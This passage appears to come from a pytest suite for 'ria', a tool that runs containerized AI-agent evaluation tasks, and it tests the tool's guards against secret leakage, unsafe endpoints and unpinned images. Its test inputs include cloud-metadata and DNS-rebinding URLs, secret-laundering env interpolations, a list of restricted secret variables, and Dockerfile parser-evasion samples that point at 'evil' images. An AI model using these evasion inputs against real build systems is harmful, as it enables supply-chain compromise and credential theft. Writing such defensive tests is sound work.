    (task_dir / "tests" / "Dockerfile").unlink()
    with pytest.raises(ValueError, match="tests/Dockerfile"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="docker",
            dry_run=True,
        )

    compose_path.unlink()
    _ = (task_dir / "tests" / "Dockerfile").write_text(
        f"FROM {pinned_image}\n", encoding="utf-8"
    )
    _ = (task_dir / "tests" / "docker-compose.yaml").write_text(
        clean_compose, encoding="utf-8"
    )
    with pytest.raises(ValueError, match="not supported on -e modal"):
        _ = run_task(
            task_dir,
            agent="oracle",
            env="modal",
            dry_run=True,
        )

    qa_task_dir = write_minimal_task(
        tmp_path / "qa_sidecar_art",
        "nvfp4",
        with_verifier_context=True,
    )
    _ = (qa_task_dir / "environment" / "docker-compose.yaml").write_text(
        clean_compose, encoding="utf-8"
    )
    _ = (qa_task_dir / "task.toml").write_text(
        (qa_task_dir / "task.toml").read_text(encoding="utf-8")
        + '\n[[artifacts]]\nsource = "/sidecar/judge/out.json"\nservice = "judge"\n',
        encoding="utf-8",
    )
    qa_staged = stage_qa_task(qa_task_dir, tmp_path / "qa_sidecar_staged")
    qa_toml = tomllib.loads((qa_staged / "task.toml").read_text(encoding="utf-8"))
    assert qa_toml["artifacts"] == [
        {"source": "/sidecar/judge/out.json", "service": "judge"},
        {"source": "/home/agent/qa"},
    ]
    assert (
        run_task(
            qa_staged,
            agent="oracle",
            dry_run=True,
        ).returncode
        == 0
    )


def test_codegen_excludes_custom_solve_and_blocks_ancestor_dotenv_copy(
    tmp_path: Path,
) -> None:
    pkg = tmp_path / "custom_solve_pkg"
    (pkg / "solutions").mkdir(parents=True)
    _ = (pkg / "__init__.py").write_text("", encoding="utf-8")
    _ = (pkg / "oracle.sh").write_text(
        "#!/bin/sh\necho secret_oracle\n", encoding="utf-8"
    )
    _ = (pkg / "solutions" / "solve_nvfp4.sh").write_text(
        "#!/bin/sh\necho nested_secret\n", encoding="utf-8"
    )
    _ = (pkg / "task.py").write_text(
        f"""from pathlib import Path
from typing import override

from ria import axis, container, harbor, image, stage, task


class dtype(axis):
    nvfp4 = ...
    bf16 = ...


class custom_solve_sdpa(task):
    dtype: dtype

    @override
    def instruction(self) -> str:
        return "solve"

    @override
    def build(self) -> harbor:
        base = image.from_base({pinned_image!r})
        box = container(image=base)
        solve_path = (
            Path(__file__).resolve().parent / "solutions" / "solve_nvfp4.sh"
            if self.dtype is dtype.nvfp4
            else Path(__file__).resolve().parent / "oracle.sh"
        )
        return harbor(
            agent=stage(container=box),
            verifier=stage(container=box),
            solve=solve_path,
        )
""",
        encoding="utf-8",
    )
    built = build_tasks(
        str(pkg / "task.py"),
        into=tmp_path / "out_solve",
        lint=False,
    )
    by_id = {path.name: path for path in built.written}
    assert (by_id["nvfp4"] / "solution" / "solve.sh").is_file()
    assert not (
        by_id["nvfp4"]
        / "environment"
        / "ria"
        / "src"
        / "custom_solve_pkg"
        / "solutions"
        / "solve_nvfp4.sh"
    ).exists()
    assert (by_id["bf16"] / "solution" / "solve.sh").is_file()
    assert not (
        by_id["bf16"] / "environment" / "ria" / "src" / "custom_solve_pkg" / "oracle.sh"
    ).exists()

    env_dir = tmp_path / ".env.d"
    (env_dir / "sub").mkdir(parents=True)
    secret_file = env_dir / "api_key.txt"
    _ = secret_file.write_text("sk-secret-9999\n", encoding="utf-8")
    sec_env_dir = tmp_path / "secrets.env"
    sec_env_dir.mkdir()
    sec_tok = sec_env_dir / "token.txt"
    _ = sec_tok.write_text("tok-secret-8888\n", encoding="utf-8")

    for bad_src in (secret_file, env_dir / "sub", sec_tok):
        img = image.from_base(pinned_image).copy(bad_src, "/app/leaked")
        with pytest.raises(ValueError, match="secret dotenv file refused"):
            _ = stage_image_steps(img, tmp_path / "ctx")


def test_call7_endpoint_policy_dns_and_preset_env_allowlist(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import socket

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]

    _ = (project / "ria.toml").write_text(
        """[env]
DATABASE_URL = "postgres://postgres:5432/app"
REDIS_URL = "redis://redis:6379/0"
REDIS_HOST = "redis"
PUBLIC_API = "https://api.example.com/hook"

[agent.codex_good]
agent = "codex"
model = "openai/gpt-6.2-sol"
env = { OPENAI_API_KEY = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.AbCdEfGh", OPENAI_BASE_URL = "https://api.openai.com/v1" }
kwargs = { skip_install = true }

[agent.codex_extra_env]
agent = "codex"
model = "openai/gpt-6.2-sol"
env = { CUSTOM_SAFE_FLAG = "alpha-123" }
kwargs = { skip_install = true }

[agent.codex_unknown_url]
agent = "codex"
model = "openai/gpt-6.2-sol"
env = { SNEAKY_TARGET = "https://api.example.com/v1" }
kwargs = { skip_install = true }

[agent.codex_unknown_hostport]
agent = "codex"
model = "openai/gpt-6.2-sol"
env = { SNEAKY_ADDR = "127.0.0.1:8080" }
kwargs = { skip_install = true }

[agent.codex_unknown_fqdn]
agent = "codex"
model = "openai/gpt-6.2-sol"
env = { SNEAKY_HOST = "api.evil.com" }
kwargs = { skip_install = true }

[agent.codex_unknown_ipv6]
agent = "codex"
model = "openai/gpt-6.2-sol"
env = { SNEAKY_V6 = "[::1]:8080" }
kwargs = { skip_install = true }
""",
        encoding="utf-8",
    )

    dns_calls: list[str] = []

    def fail_if_dns_called(host: str, port: object) -> list[object]:
        dns_calls.append(host)
        raise AssertionError(f"unexpected DNS lookup during dry_run: {host}:{port}")

    monkeypatch.setattr("ria.run.socket.getaddrinfo", fail_if_dns_called)
    assert (
        run_task(
            task_dir,
            agent="codex_good",
            dry_run=True,
            root=project,
        ).returncode
        == 0
    )
    assert dns_calls == []

    with pytest.raises(
        ValueError, match="agent env var 'CUSTOM_SAFE_FLAG' is not allowed"
    ):
        _ = run_task(
            task_dir,
            agent="codex_extra_env",
            dry_run=True,
            root=project,
        )
    assert (
        run_task(
            task_dir,
            agent="codex_extra_env",
            dry_run=True,
            root=project,
            dangerously_allow_vanilla_tasks=True,
        ).returncode
        == 0
    )

    for sneaky in (
        "codex_unknown_url",
        "codex_unknown_hostport",
        "codex_unknown_fqdn",
        "codex_unknown_ipv6",
    ):
        with pytest.raises(ValueError, match="unknown endpoint env var"):
            _ = run_task(
                task_dir,
                agent=sneaky,
                dry_run=True,
                root=project,
                dangerously_allow_vanilla_tasks=True,
            )

    for bad_endpoint_env in (
        {"OPENAI_BASE_URL": "http://api.openai.com/v1"},
        {"OPENAI_BASE_URL": "https://1.1.1.1/v1"},
        {"OPENAI_BASE_URL": "https://[2606:4700:4700::1111]/v1"},
        {"OPENAI_BASE_URL": "https://*.openai.com/v1"},
        {"OPENAI_BASE_URL": "https://user:pass@api.openai.com/v1"},
        {"OPENAI_HOST": "http://api.openai.com"},
        {"OPENAI_HOST": "1.1.1.1"},
    ):
        bad_preset = agent_preset(agent="terminus-2", env=bad_endpoint_env)
        with pytest.raises(ValueError):
            _ = build_harbor_command(
                task_dir,
                tmp_path / "job_bad_ep",
                bad_preset,
                env_backend="docker",
                model=None,
                effort=None,
                lookup_env={},
            )

    for bad_shared in (
        {"CUSTOM_HTTP": "http://api.example.com/v1"},
        {"CUSTOM_IP": "https://1.1.1.1/v1"},
        {"CUSTOM_META": "https://169.254.169.254/latest"},
    ):
        with pytest.raises(ValueError):
            _ = build_harbor_command(
                task_dir,
                tmp_path / "job_bad_shared",
                agent_preset(agent="oracle"),
                env_backend="docker",
                model=None,
                effort=None,
                lookup_env={},
                shared_env=bad_shared,
            )

    with pytest.raises(ValueError, match="local or metadata hostname"):
        _ = build_harbor_command(
            task_dir,
            tmp_path / "job_nip_static",
            agent_preset(
                agent="terminus-2",
                env={"OPENAI_BASE_URL": "https://169.254.169.254.nip.io/v1"},
            ),
            env_backend="docker",
            model=None,
            effort=None,
            lookup_env={},
            resolve_endpoints=False,
        )

    nip_preset = agent_preset(
        agent="terminus-2",
        env={"OPENAI_BASE_URL": "https://rebind-test.example/v1"},
    )

    def fake_nip_dns(
        host: str, port: object
    ) -> list[
        tuple[socket.AddressFamily, socket.SocketKind, int, str, tuple[str, int]]
    ]:
        _ = (host, port)
        return [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0)),
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 0)),
        ]

    monkeypatch.setattr("ria.run.socket.getaddrinfo", fake_nip_dns)
    with pytest.raises(ValueError, match="non-global IP"):
        _ = build_harbor_command(
            task_dir,
            tmp_path / "job_nip",
            nip_preset,
            env_backend="docker",
            model=None,
            effort=None,
            lookup_env={},
            resolve_endpoints=True,
        )

    def raise_dns_error(host: str, port: object) -> list[object]:
        _ = (host, port)
        raise socket.gaierror("nxdomain")

    monkeypatch.setattr("ria.run.socket.getaddrinfo", raise_dns_error)
    with pytest.raises(ValueError, match="failed DNS resolution"):
        _ = build_harbor_command(
            task_dir,
            tmp_path / "job_nx",
            nip_preset,
            env_backend="docker",
            model=None,
            effort=None,
            lookup_env={},
            resolve_endpoints=True,
        )

    def fake_public_dns(
        host: str, port: object
    ) -> list[
        tuple[socket.AddressFamily, socket.SocketKind, int, str, tuple[str, int]]
    ]:
        _ = (host, port)
        return [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0)),
        ]

    monkeypatch.setattr("ria.run.socket.getaddrinfo", fake_public_dns)
    _, ok_dns_env, _ = build_harbor_command(
        task_dir,
        tmp_path / "job_dns_ok",
        nip_preset,
        env_backend="docker",
        model=None,
        effort=None,
        lookup_env={},
        resolve_endpoints=True,
    )
    assert ok_dns_env["OPENAI_BASE_URL"] == "https://rebind-test.example/v1"


def test_call4_cwd_root_discovery_blocked_env_sources_and_collisions(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from cyclopts import UnknownOptionError

    from ria.ria import ria

    with pytest.raises(UnknownOptionError):
        _ = ria.parse_args(["run", "t", "-r", "."], exit_on_error=False)
    with pytest.raises(UnknownOptionError):
        _ = ria.parse_args(["test", "t", "-r", "."], exit_on_error=False)

    supplier = tmp_path / "supplier"
    supplier.mkdir()
    _ = (supplier / "ria.toml").write_text(
        """[env]
LAUNDER = "${AWS_SECRET_ACCESS_KEY}"

[agent.supplier_preset]
agent = "codex"
""",
        encoding="utf-8",
    )
    supplier_task = write_minimal_task(supplier, "nvfp4")
    unrelated = tmp_path / "unrelated_cwd"
    unrelated.mkdir()

    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "aws-secret")
    monkeypatch.setenv("CLOUDFLARE_API_TOKEN", "cf-secret")
    monkeypatch.setenv("STRIPE_SECRET_KEY", "sk-stripe")
    monkeypatch.chdir(unrelated)

    res = run_task(
        supplier_task,
        agent="oracle",
        dry_run=True,
    )
    assert res.returncode == 0
    assert res.env_keys == ()
    assert res.job_dir.parent == unrelated.resolve() / "job"

    with pytest.raises(ValueError, match="--root DIR"):
        _ = run_task(
            supplier_task,
            agent="supplier_preset",
            dry_run=True,
        )

    with pytest.raises(
        ValueError, match="restricted host variable.*AWS_SECRET_ACCESS_KEY"
    ):
        _ = run_task(
            supplier_task,
            agent="oracle",
            dry_run=True,
            root=supplier,
        )

    monkeypatch.chdir(supplier_task)
    with pytest.raises(ValueError, match="refusing to run from inside task directory"):
        _ = run_task(
            supplier_task,
            agent="oracle",
            dry_run=True,
        )

    outer = tmp_path / "outer"
    inner = outer / "inner"
    inner.mkdir(parents=True)
    _ = (outer / "ria.toml").write_text("[env]\n", encoding="utf-8")
    _ = (inner / "ria.toml").write_text("[env]\n", encoding="utf-8")
    os.chmod(inner, 0o777)
    monkeypatch.chdir(inner)
    with pytest.raises(ValueError, match="untrusted ancestor config refused"):
        _ = run_task(
            supplier_task,
            agent="oracle",
            dry_run=True,
        )

    monkeypatch.chdir(unrelated)
    for bad_root in (supplier_task, unrelated):
        with pytest.raises(ValueError):
            _ = run_task(
                supplier_task,
                agent="oracle",
                dry_run=True,
                root=bad_root,
            )
    sym_root = tmp_path / "sym_root"
    os.symlink(outer, sym_root)
    with pytest.raises(ValueError, match="cannot be a symlink"):
        _ = run_task(
            supplier_task,
            agent="oracle",
            dry_run=True,
            root=sym_root,
        )

    for bad_src in (
        "AWS_SECRET_ACCESS_KEY",
        "CLOUDFLARE_API_TOKEN",
        "STRIPE_SECRET_KEY",
        "TURSO_AUTH_TOKEN",
        "SOPS_AGE_KEY",
        "VAULT_TOKEN",
        "TELEGRAM_BOT_TOKEN",
    ):
        with pytest.raises(ValueError, match="restricted host variable"):
            _ = expand_env({"ALIAS": f"${{{bad_src}}}"}, {bad_src: "secret"})

    for bad_tmpl in ("${HF_TOKEN:-fallback}", "$HF_TOKEN", "${A:-${B}}", "bad$"):
        with pytest.raises(ValueError, match="unsupported env interpolation syntax"):
            _ = expand_env({"OUT": bad_tmpl}, {"HF_TOKEN": "tok"})

    _ = (outer / "ria.toml").write_text(
        """[env]
OPENAI_API_KEY = "from-shared"

[agent.collide]
agent = "terminus-2"
env = { OPENAI_API_KEY = "from-preset" }
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="conflicting environment variable"):
        _ = run_task(
            supplier_task,
            agent="collide",
            dry_run=True,
            root=outer,
        )

    _ = (outer / "ria.toml").write_text(
        """[env]
TZ = "UTC"
""",
        encoding="utf-8",
    )
    monkeypatch.setenv("TZ", "UTC")
    with pytest.raises(ValueError, match="conflicting environment variable"):
        _ = run_task(
            supplier_task,
            agent="oracle",
            dry_run=True,
            root=outer,
        )


def test_call3_scary_flags_strict_fail_closed_and_vanilla_guards(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    from cyclopts import UnknownOptionError

    from ria.ria import ria

    monkeypatch.setenv("COLUMNS", "200")
    for subcmd, expected_flags in (
        (
            "build",
            (
                "--dangerously-allow-unpinned-containers",
                "--dangerously-allow-raw-dockerfile",
                "--dangerously-allow-extra-toml",
            ),
        ),
        (
            "run",
            (
                "--dangerously-allow-unpinned-containers",
                "--dangerously-allow-vanilla-tasks",
                "--dangerously-allow-modal-compose",
            ),
        ),
        (
            "test",
            (
                "--dangerously-allow-unpinned-containers",
                "--dangerously-allow-vanilla-tasks",
                "--dangerously-allow-modal-compose",
            ),
        ),
    ):
        with pytest.raises(SystemExit) as exc:
            ria([subcmd, "--help"])
        assert exc.value.code == 0
        help_out = capsys.readouterr().out
        for flag in expected_flags:
            assert flag in help_out
        assert "--no-dangerously-" not in help_out
        assert "--allow-unpinned" not in help_out
        assert "--allow-raw-dockerfile" not in help_out

    for bad_argv in (
        ["build", "x.py", "--allow-unpinned"],
        ["build", "x.py", "--allow-raw-dockerfile"],
        ["build", "x.py", "--no-dangerously-allow-unpinned-containers"],
        ["build", "x.py", "--no-dangerously-allow-raw-dockerfile"],
        ["build", "x.py", "--no-dangerously-allow-extra-toml"],
        ["run", "t", "--allow-unpinned"],
        ["run", "t", "--no-dangerously-allow-vanilla-tasks"],
        ["run", "t", "--no-dangerously-allow-modal-compose"],
        ["test", "t", "--no-dangerously-allow-vanilla-tasks"],
        ["test", "t", "--no-dangerously-allow-modal-compose"],
    ):
        with pytest.raises(UnknownOptionError):
            _ = ria.parse_args(bad_argv, exit_on_error=False)

    task_dir = write_minimal_task(tmp_path / "strict_proj", "nvfp4")
    assert (
        run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
        ).returncode
        == 0
    )

    orig_toml = (task_dir / "task.toml").read_text(encoding="utf-8")
    for mutated_toml in (
        orig_toml.replace(
            'network_mode = "no-network"\nworkdir = "/home/agent"',
            'network_mode = "public"\nworkdir = "/home/agent"',
        ),
        orig_toml.replace('environment_mode = "separate"\n', ""),
        orig_toml.replace("retries = 1", "retries = 2"),
        orig_toml.replace("/opt/ria/bin/ria setup", "ria setup"),
        orig_toml.replace("timeout_sec = 600.0\n", ""),
        orig_toml + '\n[environment]\ndocker_image = "ubuntu:latest"\n',
        orig_toml + '\n[verifier]\ncollect = ["/ria"]\n',
        orig_toml
        + '\n[[artifacts]]\nsource = "/sidecar/ghost/out.json"\nservice = "ghost"\n',
        orig_toml
        + '\n[[artifacts]]\nsource = "/sidecar/svc/out.json"\nservice = "svc"\ndestination = "home/agent/qa"\n',
        orig_toml
        + '\n[[artifacts]]\nsource = "/sidecar/svc/out.json"\nservice = " svc "\n',
        orig_toml
        + '\n[[artifacts]]\nsource = "/ria-sidecar/svc/out.json"\nservice = "svc"\n',
    ):
        if mutated_toml == orig_toml:
            continue
        _ = (task_dir / "task.toml").write_text(mutated_toml, encoding="utf-8")
        with pytest.raises(ValueError):
            _ = run_task(
                task_dir,
                agent="oracle",
                dry_run=True,
            )
    _ = (task_dir / "task.toml").write_text(orig_toml, encoding="utf-8")

    orig_test_sh = (task_dir / "tests" / "test.sh").read_text(encoding="utf-8")
    _ = (task_dir / "tests" / "test.sh").write_text(
        orig_test_sh + "echo tampered\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="canonical ria verifier script"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
        )
    _ = (task_dir / "tests" / "test.sh").write_text(orig_test_sh, encoding="utf-8")

    _ = (task_dir / "environment" / "compose.yaml").write_text(
        f'services:\n  s:\n    image: "{pinned_image}"\n', encoding="utf-8"
    )
    with pytest.raises(ValueError, match="non-canonical Compose"):
        _ = run_task(
            task_dir,
            agent="oracle",
            dry_run=True,
        )
    (task_dir / "environment" / "compose.yaml").unlink()

    vanilla_proj = tmp_path / "vanilla_proj"
    vanilla_dir = vanilla_proj / "tasks" / "ext"
    (vanilla_dir / "environment").mkdir(parents=True)
    (vanilla_dir / "tests").mkdir(parents=True)
    _ = (vanilla_dir / "instruction.md").write_text(
        "solve external\n", encoding="utf-8"
    )
    _ = (vanilla_dir / "environment" / "Dockerfile").write_text(
        f"FROM {pinned_image}\n", encoding="utf-8"
    )
    _ = (vanilla_dir / "tests" / "test.sh").write_text(
        "#!/bin/sh\necho 1 > /logs/verifier/reward.txt\n", encoding="utf-8"
    )
    (vanilla_dir / "tests" / "test.sh").chmod(0o755)
    _ = (vanilla_dir / "task.toml").write_text(
        """schema_version = "1.4"
[metadata]
task_id = "ext"
[environment]
network_mode = "public"
workdir = "/app"
[agent]
user = "root"
network_mode = "public"
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="--qa cannot be combined"):
        _ = run_task(
            vanilla_dir,
            agent="oracle",
            qa=True,
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )

    with pytest.raises(ValueError, match="strict ria validation"):
        _ = run_task(
            vanilla_dir,
            agent="oracle",
            dry_run=True,
        )

    _ = capsys.readouterr()
    res = run_task(
        vanilla_dir,
        agent="oracle",
        dry_run=True,
        dangerously_allow_vanilla_tasks=True,
    )
    assert res.returncode == 0
    banner = capsys.readouterr().err
    assert "WARNING: --dangerously-allow-vanilla-tasks enabled" in banner
    assert "healthcheck" in banner
    assert "verifier" in banner

    _ = (vanilla_dir / "task.toml").write_text(
        """schema_version = "1.4"
[metadata]
task_id = "ext"
[verifier.env]
JUDGE_SECRET = "super-secret-value-do-not-print"
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="environment_mode is not 'separate'"):
        _ = run_task(
            vanilla_dir,
            agent="oracle",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )

    _ = (vanilla_dir / "task.toml").write_text(
        """schema_version = "1.4"
[metadata]
task_id = "ext"
""",
        encoding="utf-8",
    )
    _ = (vanilla_dir / "environment" / "Dockerfile").write_text(
        "FROM ubuntu:latest\n", encoding="utf-8"
    )
    with pytest.raises(ValueError, match="unpinned"):
        _ = run_task(
            vanilla_dir,
            agent="oracle",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )
    ok_both = run_task(
        vanilla_dir,
        agent="oracle",
        dry_run=True,
        dangerously_allow_vanilla_tasks=True,
        dangerously_allow_unpinned_containers=True,
    )
    assert ok_both.returncode == 0

    _ = (vanilla_dir / "task.toml").write_text(
        """schema_version = "1.4"
[metadata]
task_id = "ext"
[agent]
allowed_hosts = ["169.254.169.254"]
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="non-global/private/metadata"):
        _ = run_task(
            vanilla_dir,
            agent="oracle",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
            dangerously_allow_unpinned_containers=True,
        )


def test_buildkit_dockerfile_parser_heredoc_mount_continuation_and_directives(
    tmp_path: Path,
) -> None:
    heredoc_cases = [
        f"""FROM {pinned_image}
RUN !((0<<EOF)) || true
FROM unpinned:latest
RUN <<EOF
true
EOF
""",
        f"""FROM {pinned_image}
RUN cat << EOF
FROM scratch AS spoof_space
EOF
FROM spoof_space
""",
        f"""FROM {pinned_image}
RUN cat <<E\\OF
FROM scratch AS spoof_esc
EOF
FROM spoof_esc
""",
        f"""FROM {pinned_image}
RUN cat <<E'O'F
FROM scratch AS spoof_sq
EOF
FROM spoof_sq
""",
        f"""FROM {pinned_image}
RUN cat <<"E"OF
FROM scratch AS spoof_dq
EOF
FROM spoof_dq
""",
        f"""FROM {pinned_image}
RUN cat <<""EOF
FROM scratch AS spoof_emptyq
EOF
FROM spoof_emptyq
""",
    ]
    for df in heredoc_cases:
        assert dockerfile_unpinned_refs_text(df), df

    mount_cases = [
        f'FROM {pinned_image}\nRUN --mount=type=bind,"from=evil:1",target=/mnt true\n',
        f'FROM {pinned_image}\nRUN --mount=type=cache,"from=evil:2",target=/cache true\n',
        f'FROM {pinned_image}\nRUN --mount="from=evil:3",target=/mnt true\n',
        f'FROM {pinned_image}\nRUN --mount=type=bind,target="/a b","from=evil:4" true\n',
        f'FROM {pinned_image}\nRUN --mount="from=evil:5,target=/mnt true\n',
        f'FROM {pinned_image}\nONBUILD RUN --mount=type=bind,"from=evil:6",target=/mnt true\n',
    ]
    for df in mount_cases:
        assert dockerfile_unpinned_refs_text(df), df

    continuation_and_split_cases = [
        f"FROM {pinned_image}\nCOPY --from=\\\nevil:1 /a /b\n",
        f"FROM {pinned_image}\nRUN --mount=type=bind,\\\nfrom=evil:2,target=/mnt true\n",
        f"FROM {pinned_image}\nFR\\\nOM evil:3\n",
        f"FROM {pinned_image}\nFROM scratch\\\n.invalid/evil:4\n",
        f"FROM {pinned_image}\nRUN echo ok \\\r#\nFROM evil:5\n",
        f"FROM {pinned_image}\nRUN echo ok \\\x0c#\nFROM evil:6\n",
        f"FROM {pinned_image}\nRUN echo ok \\\u2028#\nFROM evil:7\n",
        "# note\rRUN true \\\nFROM evil:8\n",
    ]
    for df in continuation_and_split_cases:
        assert dockerfile_unpinned_refs_text(df), df

    directive_cases = [
        f"# check=skip=all\n# syntax=evil.invalid/frontend:1\nFROM {pinned_image}\n",
        f"# check=skip=all\n# escape=`\nFROM {pinned_image}\nRUN true # \\\nFROM evil:9\n",
        f"# syntax=evil.invalid/frontend:2 @sha256:{pinned_digest}\nFROM {pinned_image}\n",
        f"# syntax=docker/dockerfile@sha256:{pinned_digest} trailing\nFROM {pinned_image}\n",
        "FROM\x0cevil:10\n",
        "FROM\x0bevil:11\n",
        "FROM\revil:12\n",
        "\x0cFROM evil:13\n",
        f"FROM {pinned_image}\nCOPY\x0c--from=evil:14 /a /b\n",
        f"FROM {pinned_image}\nCOPY --link\x0c--from=evil:15 /a /b\n",
        f"FROM {pinned_image}\nRUN\x0c--mount=type=bind,from=evil:16,target=/m true\n",
        f"FROM {pinned_image}\nONBUILD\x0cRUN --mount=type=bind,from=evil:17,target=/m true\n",
        f"#\x0cescape=`\nFROM {pinned_image}\nRUN true # \\\nFROM evil:18\n",
        f"\x0c# escape=`\nFROM {pinned_image}\nRUN true # \\\nFROM evil:19\n",
        f"FROM {pinned_image}\nCOPY\x0c<<EOF /dst\nFROM scratch AS fakews\nEOF\nFROM fakews\n",
    ]
    for df in directive_cases:
        assert dockerfile_unpinned_refs_text(df), df

    for ws_secret_df, ws_secret in (
        ("ENV\x0cSECRET=dummy_ws_secret_1234\n", "dummy_ws_secret_1234"),
        ("ARG\x0cSECRET=dummy_ws_arg_5678\n", "dummy_ws_arg_5678"),
    ):
        ws_redacted: list[tuple[str, str]] = []
        ws_rendered, ws_changed = sanitize_dockerfile_text(
            ws_secret_df,
            rel_label="tests/Dockerfile",
            strip_dotenv_copy=True,
            redact_env=True,
            redacted=ws_redacted,
        )
        assert ws_changed is True
        assert ws_secret not in ws_rendered
        assert any(val == ws_secret for _, val in ws_redacted)

    dsl_unpinned_mount = image.from_base(pinned_image).run(
        "--mount=type=bind,from=evil:latest,target=/mnt ls /mnt"
    )
    assert dsl_unpinned_mount.is_pinned is False
    assert dsl_unpinned_mount.unpinned_refs() == ("evil:latest",)

    mounted_mod = tmp_path / "mounted_sdpa.py"
    _ = mounted_mod.write_text(
        f"""from pathlib import Path
from ria import container, harbor, image, stage, task

class mounted_sdpa_task(task):
    dtype: str = "nvfp4"

    def instruction(self) -> str:
        return "implement nvfp4 sdpa"

    def grade(self, out: Path) -> float:
        _ = out
        return 1.0

    def build(self) -> harbor:
        return harbor(
            agent=stage(
                container=container(
                    image=image.from_base({pinned_image!r}).run(
                        "--mount=type=bind,from=evil:latest,target=/mnt ls /mnt"
                    )
                )
            ),
            verifier=stage(
                container=container(image=image.from_base({pinned_image!r}))
            ),
        )
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="unpinned"):
        _ = build_tasks(
            str(mounted_mod),
            into=tmp_path / "built",
            lint=False,
        )

    with pytest.raises(ValueError, match="cannot escape"):
        _ = validate_compose_local_path(
            "sub/repo.git/",
            filename="docker-compose.yaml",
            label="build.context",
        )
    assert (
        validate_compose_local_path(
            ".",
            filename="docker-compose.yaml",
            label="build.context",
        )
        == "."
    )
    assert (
        validate_compose_local_path(
            "Dockerfile.judge",
            filename="docker-compose.yaml",
            label="build.dockerfile",
        )
        == "Dockerfile.judge"
    )
    assert (
        validate_compose_local_path(
            "sidecar/judge",
            filename="docker-compose.yaml",
            label="build.context",
        )
        == "sidecar/judge"
    )
    for bad_remote in (
        "evil.example/org/repo",
        "1.2.3.4/repo",
        ".env",
        "sidecar/judge/",
        "a b/c",
    ):
        with pytest.raises(ValueError, match="must stay inside task directory"):
            _ = validate_compose_local_path(
                bad_remote,
                filename="docker-compose.yaml",
                label="build.context",
            )
    open_braces = '{"a":' * 40
    close_braces = "}" * 40
    deep_json = f"{open_braces}1{close_braces}"
    with pytest.raises(ValueError, match="nesting cap"):
        _ = parse_compose_manifest(deep_json, filename="docker-compose.yaml")


def test_buildkit_dockerfile_and_compose_differential_regressions(
    tmp_path: Path,
) -> None:
    from ria.compose import parse_compose_manifest, validate_compose_manifest
    from ria.container import is_digest_pinned_ref

    assert "evil/frontend:latest" in dockerfile_unpinned_refs_text(
        f"#!/usr/bin/env docker\n# syntax=evil/frontend:latest\nFROM {pinned_image}\n"
    )
    assert "evil/frontend:latest" in dockerfile_unpinned_refs_text(
        f"// syntax=evil/frontend:latest\nFROM {pinned_image}\n"
    )
    assert "evil/frontend:latest" in dockerfile_unpinned_refs_text(
        '{"syntax": "evil/frontend:latest"}\n'
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs_text(
        f"# foo=bar\n# escape=`\nFROM {pinned_image}\nRUN echo ok `\nFROM ubuntu:latest\n"
    )

    quoted_mount = image.from_base(pinned_image).run(
        '--mount="type=bind,from=ubuntu:latest,target=/mnt" ls /mnt'
    )
    assert "ubuntu:latest" in quoted_mount.unpinned_refs()
    assert "ubuntu:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN --mount='type=tmpfs,target=/a b' --mount=type=bind,from=ubuntu:latest,target=/mnt true\n"
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nCOPY --chown='0: 0' --from=ubuntu:latest /bin/sh /tmp/sh\n"
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs_text(
        f"FROM {pinned_image}\nRUN \\\r\r\n--mount=type=bind,from=ubuntu:latest,target=/mnt echo pwned\n"
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs_text(
        f'FROM {pinned_image}\nRUN echo "${{x:-" <<"WORKDIR /tmp" "}}"\nFROM ubuntu:latest\nWORKDIR /tmp\n'
    )
    assert "ubuntu:latest" in dockerfile_unpinned_refs_text(
        f'FROM {pinned_image}\nRUN echo \u0661<<"WORKDIR /tmp"\nFROM ubuntu:latest\nWORKDIR /tmp\n'
    )
    assert "alpine:3.20" in dockerfile_unpinned_refs_text(
        '# escape=`\nFROM scratch AS unused_stage\nCOPY "foo`" <<\'USER root\' " /dst\nFROM alpine:3.20\nENV VERIFIER_SECRET=sk-backtick\nUSER root\n'
    )
    with pytest.raises(ValueError, match="trailing backslash"):
        _ = image.from_base(pinned_image).run("echo trailing \\")

    for bad_ref in (
        f"UPPERCASE/Image@sha256:{pinned_digest}",
        f"http://evil.com/a@sha256:{pinned_digest}",
        f"--flag=a@sha256:{pinned_digest}",
        f"a:t1:t2@sha256:{pinned_digest}",
        f"a//b@sha256:{pinned_digest}",
        f":tag@sha256:{pinned_digest}",
    ):
        assert not is_digest_pinned_ref(bad_ref), bad_ref
    assert is_digest_pinned_ref(f"localhost:5000/org/repo:v1@sha256:{pinned_digest}")

    raw_df = tmp_path / "Trailing.Dockerfile"
    _ = raw_df.write_text(
        f"FROM {pinned_image}\nUSER 1000\nRUN echo swallow \\\n", encoding="utf-8"
    )
    raw_task = tmp_path / "raw_trail.py"
    _ = raw_task.write_text(
        f"""from pathlib import Path
from typing import override
from ria import axis, container, harbor, image, stage, task

class dtype(axis):
    nvfp4 = ...

